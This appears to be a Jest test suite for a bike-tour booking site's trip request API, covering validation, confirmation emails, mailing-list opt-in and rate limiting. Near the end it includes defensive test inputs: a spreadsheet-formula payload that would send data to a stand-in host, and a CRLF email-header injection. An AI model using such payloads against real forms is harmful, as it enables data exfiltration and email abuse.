/**
 * API Route Tests: /api/anfragen (trip request form)
 */

import { NextRequest } from 'next/server';

process.env.RESEND_API_KEY = 'test-api-key';

jest.mock('next/server', () => ({
  NextRequest: jest.fn(),
  NextResponse: {
    json: (data: unknown, init?: { status?: number }) => ({
      json: async () => data,
      status: init?.status || 200,
    }),
  },
}));

const mockEmailSend = jest.fn().mockResolvedValue({ data: { id: 'mock-email-id' }, error: null });
jest.mock('resend', () => ({
  Resend: jest.fn().mockImplementation(() => ({
    emails: { send: mockEmailSend },
  })),
}));

const { POST, GET } = require('@/app/[locale]/api/anfragen/route');

const mockConsoleError = jest.spyOn(console, 'error').mockImplementation(() => {});
const mockConsoleLog = jest.spyOn(console, 'log').mockImplementation(() => {});

const validPayload = {
  firstName: ' Anna ',
  email: 'Anna@Example.de',
  months: ['2027-05-06', '2027-10-28'],
  travelers: '1',
  level: 'intermediate-light',
  diet: ['vegetarian', 'other'],
  message: 'Schwarz, mit Panela.',
  mailingList: true,
  referral_note: '',
  locale: 'de',
  source: 'anfrage-page',
};

const createRequest = (body: unknown) => ({ json: async () => body }) as unknown as NextRequest;
const post = (body: unknown) => POST(createRequest(body), { params: Promise.resolve({ locale: 'de' }) });

describe('POST /api/anfragen', () => {
  beforeEach(() => {
    mockEmailSend.mockClear();
  });

  afterAll(() => {
    mockConsoleError.mockRestore();
    mockConsoleLog.mockRestore();
  });

  it('accepts a valid request and notifies Julian with all fields', async () => {
    const response = await post(validPayload);

    expect(response.status).toBe(201);

    const email = mockEmailSend.mock.calls[0][0];
    expect(email.to).toBe('julian@senderobiketrails.com');
    expect(email.replyTo).toBe('anna@example.de');
    expect(email.subject).toBe('Neue Reiseanfrage – Anna');
    expect(email.text).toContain('Termine: 06.05. – 14.05.2027, 28.10. – 05.11.2027');
    expect(email.text).toContain('Reisende: 1');
    expect(email.text).toContain('Level: intermediate-light');
    expect(email.text).toContain('Essen: vegetarisch, etwas anderes');
    expect(email.text).toContain('Mailingliste: ja');
    expect(email.text).toContain('Schwarz, mit Panela.');
  });

  it('accepts a minimal request without the optional answers', async () => {
    const response = await post({
      firstName: 'Anna',
      email: 'anna@example.de',
      months: ['flexible'],
      travelers: '2',
    });

    expect(response.status).toBe(201);
    expect(mockEmailSend.mock.calls[0][0].text).toContain('Mailingliste: nein');
    expect(mockEmailSend.mock.calls[0][0].text).toContain('Essen: –');
  });

  it('rejects a request without a date or number of people', async () => {
    expect((await post({ ...validPayload, months: [] })).status).toBe(400);
    expect((await post({ ...validPayload, travelers: null })).status).toBe(400);
    expect(mockEmailSend).not.toHaveBeenCalled();
  });

  it('keeps food preferences out of the logs', async () => {
    mockConsoleLog.mockClear();
    await post(validPayload);

    expect(JSON.stringify(mockConsoleLog.mock.calls)).not.toContain('vegetarian');
  });

  it('rejects a missing first name', async () => {
    const response = await post({ ...validPayload, firstName: '' });

    expect(response.status).toBe(400);
    expect(mockEmailSend).not.toHaveBeenCalled();
  });

  it('rejects an invalid email', async () => {
    const response = await post({ ...validPayload, email: 'anna@' });

    expect(response.status).toBe(400);
    expect(mockEmailSend).not.toHaveBeenCalled();
  });

  it('silently drops submissions that fill the honeypot', async () => {
    const response = await post({ ...validPayload, referral_note: 'Spam Inc.' });

    expect(response.status).toBe(201);
    expect(mockEmailSend).not.toHaveBeenCalled();
  });

  describe('confirmation to the visitor', () => {
    it('goes out after the email to Julian, without the free-text message', async () => {
      await post(validPayload);

      expect(mockEmailSend).toHaveBeenCalledTimes(2);
      const email = mockEmailSend.mock.calls[1][0];
      expect(email.from).toBe('Julian · sendero bike trails <julian@senderobiketrails.com>');
      expect(email.to).toBe('anna@example.de');
      expect(email.replyTo).toBe('julian@senderobiketrails.com');
      expect(email.subject).toBe('Deine Anfrage ist angekommen');
      expect(email.text).toContain('Hola Anna,');
      expect(email.html + email.text).not.toContain('Panela');
    });

    it('does not fail the request when it cannot be sent', async () => {
      mockEmailSend
        .mockResolvedValueOnce({ data: { id: 'julian' }, error: null })
        .mockResolvedValueOnce({ data: null, error: { message: 'quota' } });

      expect((await post(validPayload)).status).toBe(201);
    });

    it('is not sent when the email to Julian fails', async () => {
      mockEmailSend.mockResolvedValueOnce({ data: null, error: { message: 'quota' } });
      await post(validPayload);

      expect(mockEmailSend).toHaveBeenCalledTimes(1);
    });
  });

  describe('mailing list opt-in', () => {
    const webhookUrl = 'https://script.google.com/test-webhook';

    beforeEach(() => {
      process.env.GOOGLE_SHEETS_WEBHOOK_URL = webhookUrl;
      global.fetch = jest.fn().mockResolvedValue({ ok: true });
    });

    afterEach(() => {
      delete process.env.GOOGLE_SHEETS_WEBHOOK_URL;
    });

    it('adds the email to the mailing list when opted in', async () => {
      await post(validPayload);

      expect(global.fetch).toHaveBeenCalledWith(webhookUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ email: 'anna@example.de' }),
        signal: expect.anything(),
      });
    });

    it('does not touch the mailing list without opt-in', async () => {
      await post({ ...validPayload, mailingList: false });

      expect(global.fetch).not.toHaveBeenCalled();
    });

    it('does not touch the mailing list when the request email fails', async () => {
      mockEmailSend.mockResolvedValueOnce({ data: null, error: { message: 'quota' } });
      await post(validPayload);

      expect(global.fetch).not.toHaveBeenCalled();
    });

    it('still succeeds when the mailing list webhook fails', async () => {
      global.fetch = jest.fn().mockResolvedValue({ ok: false, status: 500 });
      const response = await post(validPayload);

      expect(response.status).toBe(201);
      expect(mockEmailSend).toHaveBeenCalledTimes(2);
    });
  });

  it('reports an error when Resend returns one, so no request is lost silently', async () => {
    mockEmailSend.mockResolvedValueOnce({
      data: null,
      error: { name: 'daily_quota_exceeded', message: 'quota' },
    });
    const response = await post(validPayload);

    expect(response.status).toBe(502);
    expect((await response.json()).success).toBe(false);
  });

  it('reports an error when sending throws', async () => {
    mockEmailSend.mockRejectedValueOnce(new Error('resend down'));
    const response = await post(validPayload);

    expect(response.status).toBe(502);
  });

  it('rejects emails that carry a spreadsheet formula', async () => {
    const response = await post({ ...validPayload, email: '=HYPERLINK("http://evil.example/?x="&A1,"ok")&"@x.yz' });

    expect(response.status).toBe(400);
    expect(mockEmailSend).not.toHaveBeenCalled();
  });

  it('keeps line breaks in the name out of the subject and the email fields', async () => {
    await post({ ...validPayload, firstName: 'Anna\r\nBcc: x@evil.example' });

    const email = mockEmailSend.mock.calls[0][0];
    expect(email.subject).toBe('Neue Reiseanfrage – Anna Bcc: x@evil.example');
    expect(email.text).toContain('Vorname: Anna Bcc: x@evil.example\n');
  });

  it('rejects an overlong first name', async () => {
    expect((await post({ ...validPayload, firstName: 'A'.repeat(101) })).status).toBe(400);
  });

  it('rejects a body that is not a form', async () => {
    expect((await post(null)).status).toBe(400);
    expect((await post('text')).status).toBe(400);
  });

  it('blocks the sixth request from the same IP', async () => {
    const request = {
      json: async () => validPayload,
      headers: { get: () => '203.0.113.7' },
    } as unknown as NextRequest;
    const send = () => POST(request, { params: Promise.resolve({ locale: 'de' }) });

    for (let i = 0; i < 5; i++) expect((await send()).status).toBe(201);
    expect((await send()).status).toBe(429);
    expect(mockEmailSend).toHaveBeenCalledTimes(10); // two emails per request
  });
});

describe('GET /api/anfragen', () => {
  it('returns 405', async () => {
    const response = await GET();
    expect(response.status).toBe(405);
  });
});
